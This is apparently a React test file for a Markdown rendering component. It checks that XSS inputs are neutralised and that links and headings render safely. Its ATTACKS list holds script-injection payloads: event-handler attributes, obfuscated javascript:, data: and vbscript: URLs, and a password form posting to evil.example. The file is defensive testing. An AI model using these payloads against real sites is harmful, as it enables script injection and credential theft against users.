import { render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { Markdown } from "./markdown";

/** Texts that try to run code. A model can repeat any of them from an email or a web page. */
const ATTACKS = [
  "<script>window.pwned=1</script>",
  '<img src=x onerror="window.pwned=1">',
  "<svg/onload=window.pwned=1>",
  '<iframe srcdoc="<script>parent.pwned=1</script>"></iframe>',
  "[click](javascript:window.pwned=1)",
  "[click](JaVaScRiPt:window.pwned=1)",
  "[click](java\tscript:window.pwned=1)",
  "[click](&#106;avascript:window.pwned=1)",
  "[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
  "[click](vbscript:msgbox)",
  "![x](javascript:window.pwned=1)",
  '![x](x" onerror="window.pwned=1)',
  "<javascript:window.pwned=1>",
  '<a href="javascript:window.pwned=1">x</a>',
  "[x]: javascript:window.pwned=1\n\n[x]",
  '<style>@import "https://evil.example"</style>',
  '<form action="https://evil.example"><input name=password></form>',
];

describe("Markdown", () => {
  it.each(ATTACKS)("does not run or load anything from %s", (text) => {
    const { container } = render(<Markdown text={text} />);
    expect(
      container.querySelector("script, img, iframe, style, form, input, object, embed"),
    ).toBeNull();
    for (const element of container.querySelectorAll("*"))
      for (const { name, value } of element.attributes) {
        expect(name).not.toMatch(/^on/i);
        if (["href", "src", "xlink:href"].includes(name))
          expect(value.replace(/\s/g, "")).not.toMatch(/^(javascript|data|vbscript):/i);
      }
    expect(Reflect.get(window, "pwned")).toBeUndefined();
  });

  it("shows pictures from the web as links, so nothing is fetched", () => {
    render(<Markdown text="![A chart](https://tracker.example/p.png)" />);
    expect(screen.getByRole("link", { name: "A chart" })).toHaveAttribute(
      "href",
      "https://tracker.example/p.png",
    );
  });

  it("opens links without telling the target where they were", () => {
    render(<Markdown text="[Docs](https://example.com)" />);
    const link = screen.getByRole("link", { name: "Docs" });
    expect(link).toHaveAttribute("target", "_blank");
    expect(link.getAttribute("rel")).toContain("noreferrer");
  });

  it("keeps the page's own heading the only main heading", () => {
    render(<Markdown text={"# Report\n\n## Findings"} />);
    expect(screen.getByRole("heading", { level: 2, name: "Report" })).toBeVisible();
    expect(screen.queryByRole("heading", { level: 1 })).toBeNull();
  });

  it("shows code with its language and a copy button", () => {
    render(<Markdown text={"```python\nprint('<b>')\n```"} />);
    expect(screen.getByText("python")).toBeVisible();
    expect(screen.getByText("print('<b>')")).toBeVisible();
    expect(screen.getByRole("button", { name: "Copy" })).toBeVisible();
  });
});
